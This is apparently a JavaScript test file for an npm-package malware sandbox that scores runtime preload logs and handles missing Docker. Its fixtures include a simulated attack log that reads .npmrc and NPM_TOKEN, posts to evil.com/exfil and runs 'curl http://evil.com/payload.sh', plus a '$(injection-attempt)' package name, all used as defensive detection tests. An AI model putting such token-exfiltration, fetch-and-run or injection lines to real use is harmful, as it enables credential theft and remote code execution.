const fs = require('fs');
const path = require('path');
const {
  test, asyncTest, assert, assertIncludes,
  addSkipped
} = require('../test-utils');

async function runSandboxPreloadTests() {
  console.log('\n=== SANDBOX PRELOAD INTEGRATION TESTS ===\n');

  const {
    isDockerAvailable,
    imageExists,
    runSandbox,
    scoreFindings,
    analyzePreloadLog,
    TIME_OFFSETS
  } = require('../../src/sandbox/index.js');

  // ── Non-Docker tests (always run) ──

  await asyncTest('SANDBOX-PRELOAD: result without Docker has no all_runs (score -1, INCONCLUSIVE)', async () => {
    // When Docker is unavailable, nothing runs: INCONCLUSIVE without all_runs —
    // all_runs is only set when multi-run actually executes.
    if (isDockerAvailable()) {
      addSkipped(1, 'Docker available — the no-Docker branch cannot be reached (covered by the all_runs test below)');
      return;
    }
    const origLog = console.log;
    console.log = () => {};
    try {
      const result = await runSandbox('lodash', {});
      assert(result.score === -1, 'No Docker should give score -1, got ' + result.score);
      assert(result.severity === 'INCONCLUSIVE', 'No Docker should be INCONCLUSIVE, got ' + result.severity);
      assert(result.all_runs === undefined, 'Result must NOT carry all_runs (multi-run never executed)');
    } finally {
      console.log = origLog;
    }
  });

  test('SANDBOX-PRELOAD: analyzePreloadLog scores combined timer + network attack', () => {
    const log =
      '[PRELOAD] INIT: Preload active. TIME_OFFSET=259200000ms (72.0h). PID=1 (t+0ms)\n' +
      '[PRELOAD] TIME: Time offset applied: +259200000ms (72.0h) (t+0ms)\n' +
      '[PRELOAD] TIMER: setTimeout delay=259200000ms (72.0h) forced to 0 (t+10ms)\n' +
      '[PRELOAD] FS_READ: SENSITIVE /home/sandboxuser/.npmrc (t+20ms)\n' +
      '[PRELOAD] ENV_ACCESS: NPM_TOKEN (t+30ms)\n' +
      '[PRELOAD] NETWORK: https.request POST evil.com/exfil (t+40ms)\n' +
      '[PRELOAD] EXEC: DANGEROUS execSync: curl http://evil.com/payload.sh (t+50ms)\n';
    const result = analyzePreloadLog(log);
    // 30 (critical timer) + 20 (sensitive read) + 40 (network after read) + 25 (exec) + 10 (env) = 125 -> 100
    assert(result.score === 100, 'Full attack should score 100, got ' + result.score);
    assert(result.findings.length === 5, 'Should have 5 findings, got ' + result.findings.length);
  });

  test('SANDBOX-PRELOAD: scoreFindings + analyzePreloadLog combined scoring', () => {
    // Simulate what happens in runSingleSandbox: scoreFindings on report + analyzePreloadLog on preload_log
    const report = {
      network: { dns_queries: ['evil.com'] },
      preload_log: '[PRELOAD] TIMER: setTimeout delay=259200000ms (72.0h) forced to 0 (t+10ms)\n'
    };
    const { score: straceSCore, findings: straceFindings } = scoreFindings(report);
    const preloadResult = analyzePreloadLog(report.preload_log);
    const combinedScore = Math.min(100, straceSCore + preloadResult.score);
    const allFindings = [...straceFindings, ...preloadResult.findings];

    assert(straceSCore === 20, 'strace score should be 20 for evil.com DNS');
    assert(preloadResult.score === 30, 'preload score should be 30 for 72h timer');
    assert(combinedScore === 50, 'Combined should be 50, got ' + combinedScore);
    assert(allFindings.length === 2, 'Should have 2 total findings');
  });

  test('SANDBOX-PRELOAD: TIME_OFFSETS cover immediate, 72h, 7d', () => {
    assert(TIME_OFFSETS.length === 3, 'Should have 3 offsets');
    assert(TIME_OFFSETS[0].offset === 0, 'First = 0 (immediate)');
    assert(TIME_OFFSETS[1].offset === 72 * 3600000, 'Second = 72h');
    assert(TIME_OFFSETS[2].offset === 7 * 24 * 3600000, 'Third = 7d');
  });

  await asyncTest('SANDBOX-PRELOAD: runSandbox with invalid package returns inconclusive', async () => {
    const origLog = console.log;
    console.log = () => {};
    try {
      const result = await runSandbox('$(injection-attempt)', {});
      assert(result.score === -1, 'Invalid package should return score -1, got ' + result.score);
      assert(result.severity === 'INCONCLUSIVE', 'Should be INCONCLUSIVE, got ' + result.severity);
    } finally {
      console.log = origLog;
    }
  });

  await asyncTest('SANDBOX-PRELOAD: runSandbox without Docker returns a result object', async () => {
    const origLog = console.log;
    console.log = () => {};
    try {
      const result = await runSandbox('lodash', {});
      assert(typeof result === 'object', 'Should return an object');
      assert(typeof result.score === 'number', 'Should have a score');
      assert(Array.isArray(result.findings), 'Should have findings array');
    } finally {
      console.log = origLog;
    }
  });

  // ── Docker-dependent tests (skip if unavailable or in CI) ──

  if (process.env.CI && !process.env.MUADDIB_TEST_DOCKER) {
    addSkipped(1, 'CI environment — skipping Docker sandbox tests (set MUADDIB_TEST_DOCKER=1 to enable)');
    return;
  }

  if (!isDockerAvailable()) {
    addSkipped(1, 'Docker not available — skipping Docker-dependent sandbox preload tests');
    return;
  }

  if (!imageExists()) {
    addSkipped(1, 'Sandbox Docker image not built — skipping Docker-dependent sandbox preload tests');
    return;
  }

  // These tests would run a real sandbox container — only on CI or dev machines with Docker
  await asyncTest('SANDBOX-PRELOAD: runSandbox returns result with all_runs', async () => {
    const origLog = console.log;
    const logs = [];
    console.log = (msg) => logs.push(msg);
    try {
      const result = await runSandbox('is-number', { canary: false });
      assert(typeof result === 'object', 'Should return an object');
      assert(typeof result.score === 'number', 'Should have a score');
      // all_runs must be present after a real multi-run Docker execution — a
      // conditional check here would silently pass if the field disappeared.
      assert(Array.isArray(result.all_runs), 'all_runs must be an array after a successful Docker run');
      assert(result.all_runs.length >= 1, 'Should have at least 1 run');
      for (const run of result.all_runs) {
        assert(typeof run.run === 'number', 'Run should have run number');
        assert(typeof run.label === 'string', 'Run should have label');
        assert(typeof run.score === 'number', 'Run should have score');
      }
    } finally {
      console.log = origLog;
    }
  });
}

module.exports = { runSandboxPreloadTests };
